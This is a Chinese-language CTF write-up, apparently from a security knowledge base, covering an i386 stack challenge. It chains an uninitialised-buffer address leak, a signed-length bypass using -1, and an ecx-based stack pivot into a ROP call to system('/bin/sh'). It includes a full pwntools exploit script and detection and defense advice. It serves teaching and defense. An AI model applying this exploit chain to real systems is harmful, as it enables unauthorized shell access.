---
id: binary-pwn-stack-i386-signed-length-bypass-uninit-leak-ecx-stack-pivot-rop
title: i386 栈题两漏洞串 ROP：fprintf("%s") 未终止缓冲泄漏栈/libc 地址；有符号比较 int(nbytes)>63 用 -1 绕过得到 0xFFFFFFFF 读入，再用可覆盖的 [ebp-8]→ecx 借尾声 lea esp,[ecx-4] 栈迁移调 system(/bin/sh)
type: scenario
domain: binary
path: binary/pwn/stack
technique: i386-uninitialized-fprintf-leak-signed-length-bypass-ecx-stack-pivot-rop
tags:
- pwn
- stack
- i386
- rop
- uninitialized-memory
- info-leak
- signed-comparison
- stack-pivot
- ret2system
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:53:11+08:00'
  notes: 已对照原文全文、exploit 脚本、汇编及 Windbg 截图核对；将栈地址笔误 0xffff9178c4 更正为 0xff9178c4（按截图）。fprintf %s 未终止泄漏、signed int nbytes>63 用 -1 绕过、[ebp-8] 控制 ecx 经 lea esp,[ecx-4] 迁移到 buf ROP 与原文一致；dedup 仅自身 exact，top related 候选 binary-pwn-stack-atoi-negative-length-fprintf-nonul-leak-restore-pointer-ret2system（另一篇同题草稿）为恢复 v5=&a1 后直接覆盖真实返回地址的不同利用链，非同一链；原文无受影响版本，未设 affected_versions。
url: /docs/binary/pwn/stack/binary-pwn-stack-i386-signed-length-bypass-uninit-leak-ecx-stack-pivot-rop/
draft: false
kb_aliases:
- 有符号长度比较绕过
- 负数 nbytes 绕过
- 未初始化栈泄漏 libc
- lea esp ecx-4 栈迁移
- ebp-8 控制 ecx
- i386 栈溢出 ROP ret2system
---

## 一句话结论

一道 i386（No PIE、无 canary、NX）栈题有两条漏洞：`read(fd,&buf,0x40)` 后 `fprintf(stdout,"Hello %s",&buf)` 且缓冲不补 NUL，`%s` 越过 0x40 字节继续打印栈上的残留值，泄出栈地址与 libc 地址（`setbuf+21`）；主流程 `nbytes = get_int(); if ((signed int)nbytes > 63) exit(); read(0,&buf,nbytes);` 把有符号 int 与 63 比较后当无符号大小使用，输 `-1` 即得 `0xFFFFFFFF` 的超长读入覆盖栈；函数尾声 `lea esp,[ebp-8]; pop ecx; pop ebx; pop ebp; lea esp,[ecx-4]; retn` 中 `ecx` 取自栈上被覆盖的 `[ebp-8]`，把该槽写为 `&buf+4` 就让 `ret` 落回 `buf` 开头的 ROP（`system`、`0`、`"/bin/sh"`）拿 shell。

## 原理

- **漏洞一（未初始化栈泄漏）**：`int sub_80485DB(FILE *stream, FILE *a2) { char buf; /* [esp+0h] [ebp-48h] */ printf("Enter username: "); v2=fileno(stream); read(v2,&buf,0x40u); return fprintf(a2,"Hello %s",&buf); }`。`buf` 在 `ebp-0x48`，`read` 最多 0x40 字节且不会写 `\0`；`%s` 会一路打印到碰巧为 0 的栈字节，把高地址处的残留数据带出。发 `0x27` 个 `'1'` + `\n`（共 0x28 字节）刚好让泄露从 `buf+0x28` 开始：Windbg 可见后面是 `_IO_2_1_stdout_` 指针、返回地址、`0x31313131`、栈指针（如 `0xff9178c4`）与 `setbuf+21`（`add esp,0x1c` 的返回地址）——分别读出栈地址和 libc 基址（`libc.address = leaked - libc.sym['setbuf'] - 21`）。
- **漏洞二（有符号长度比较绕过）**：`nbytes` 是 `size_t`，`get_int()` 返回的有符号数赋给它；判断写成 `(signed int)nbytes > 63`，输 `-1` 时 signed 值为 -1 不满足 `>63`，通过 `printf("Enter password(lenth %u): ", nbytes)` 后 `read(fd,&buf,nbytes)` 以 `0xFFFFFFFF` 长度读入——实际就是“想写多少写多少”的栈溢出，从 `buf`（ebp-0x4c）一路覆盖到 `[ebp-8]` 等帧内槽位。
- **尾声栈迁移**：汇编尾声 `lea esp,[ebp-8]; pop ecx; pop ebx; pop ebp; lea esp,[ecx-4]; retn`。`pop ecx` 从 `[ebp-8]` 取 `ecx`（正常是 `v5=&a1` 的地址），随后 `esp = ecx-4`，`retn` 弹出 `[ecx-4]` 作为返回地址。攻击者把溢出数据第 0x44 字节（`buf` 到 `ebp-8` 的偏移）写成 `&buf+4`（即泄露栈地址 `-0x4c+4`），则 `esp` 落到 `buf`，`ret` 跳到 `buf[0]` 的 ROP：`[buf]=system`、`[buf+4]=0`（system 返回地址）、`[buf+8]="/bin/sh"` 地址 → `system("/bin/sh")`。
- **条件**：程序无 PIE（`system` 直接用 libc 基址+符号偏移）、无栈 canary、NX 下用 ROP；libc 提供 `system` 和 `/bin/sh` 字符串。

## 触发条件

- i386 ELF、No PIE（无 canary/可溢出）、NX 开启、联网/本地输入可交互。
- 存在“读入后不终止的字符串打印”（`%s`/`strcpy`/`puts` 等）用于先泄栈与 libc（本例 `fprintf("%s")` 配合 `read(...,0x40)` 的未初始化尾）。
- 长度校验用有符号比较而后续读入按无符号长度使用（`-1` / 大负数均可）。
- 函数尾声存在以栈上可控槽位决定 `esp` 的序列（如 `lea esp,[ecx-4]`、`leave; ret`、`pop esp` 等），能把执行流迁到溢出缓冲里的 ROP。

## 利用步骤

1. `checksec`：i386、Partial RELRO、No canary、NX、No PIE（基址 0x8048000）。
2. 反编译：`sub_80485DB` 的 `read 0x40 + fprintf("%s")`；`main` 中 `(signed int)nbytes > 63` 与 `read(...,nbytes)`；尾声 `lea esp,[ecx-4]`。
3. 泄漏：`sendlineafter('username: ', '1'*0x27)`；`recvuntil('1'*0x27+'\n')`；`stack = u32(recv(4))`（栈地址）；`libc.address = u32(recv(4)) - libc.sym['setbuf'] - 21`（原文泄露的是 setbuf+21 返回地址；Windbg 截图在 windbg 中确认栈布局）。
4. 溢出：`sendlineafter('password: ', '-1')` 通过长度判断；在 `Enter password(lenth 4294967295): ` 后发 `flat(libc.sym['system'], 0, next(libc.search('/bin/sh'))) .ljust(68,'a') + p32(stack-0x4c+4)`（68 = buf 到 ebp-8 的偏移 0x44；末 4 字节覆盖 `[ebp-8]` 作 ecx）。
5. 收到 `All done, bye!` 后进入 `system("/bin/sh")`，`interactive()`。

## PoC

```python
from pwn import *
p = remote('target', port)           # 或 process('./xpwn')
libc = ELF('./libc.so.6')            # i386 libc

p.sendlineafter('username: ', '1'*0x27)
p.recvuntil('1'*0x27 + '\n')
stack = u32(p.recv(4))               # 栈地址
libc.address = u32(p.recv(4)) - libc.sym['setbuf'] - 21   # 泄露值 = setbuf+21
log.success('stack=%#x libc=%#x' % (stack, libc.address))

p.sendlineafter('password: ', '-1')  # (signed int)nbytes > 63 为 false，read 长度 0xFFFFFFFF
payload = flat(libc.sym['system'], 0, next(libc.search('/bin/sh')))
payload = payload.ljust(68, 'a') + p32(stack - 0x4c + 4)  # [ebp-8]=ecx=&buf+4 -> esp=buf
p.sendlineafter('): ', payload)
p.recvuntil('bye!\n')
p.interactive()
```

注：PoC 按原文脚本整理（`stack-0x4c+4`、`setbuf-21` 为原文偏移）；未在本机复跑。

## 变体与关联

- 同族“栈上可控槽位做迁移”：[[binary-pwn-rop-bss-fake-stack-frame-ecx-indirect-jump-mprotect-shellcode]]（mov esp,ecx 类 ecx 间接跳）、[[binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode]]（i386 ROP 链）。
- 变体：`-1` 换成其他负数或 `0x80000000` 之类让有符号比较为负的值；比较写成 `> 63` 但 unsigned 强转时同样；未初始化泄露也可用 `printf(buf)` 格式串、`write(1, buf, 0x40)`、`puts(&buf)`；迁移可换 `leave; ret`、`xchg esp, eax`、`add esp, ecx` 等，只要落点能在 ROP 缓冲内；system 需 `"/bin/sh"`，无则 `execve`/`ret2libc`。
- 边界：有 canary（需先泄露 canary）、PIE（需先用泄漏算基址）、Full RELRO+静态不相关；长度判断若先转 unsigned 或 check `nbytes > 63 && nbytes < 0x1000` 则不成立；`read` 实际读入受管道/终端缓冲限制，可分段发送。

## 检测与防御

- 检测：输入大负数或 `4294967295`/`0xFFFFFFFF` 作为长度；用户名输入接近缓冲边界长度引发超长回显（信息泄露）；ROP 链形式的超长单行（含 `"/bin/sh"`、libc 地址）；`/proc/<pid>/maps`/内核日志里异常指令指针。
- 防御：所有长度参数用无符号或做上下界校验（拒绝负数、限制上限）；`read` 后显式 `buf[n]=0` 或在 `fprintf` 用 `%.*s`/`fwrite` 固定长度；开启 stack canary、PIE、Full RELRO；避免把栈上可控值作为跳转/栈迁移寄存器；对 `system` 等使用 `execve`+固定参数。
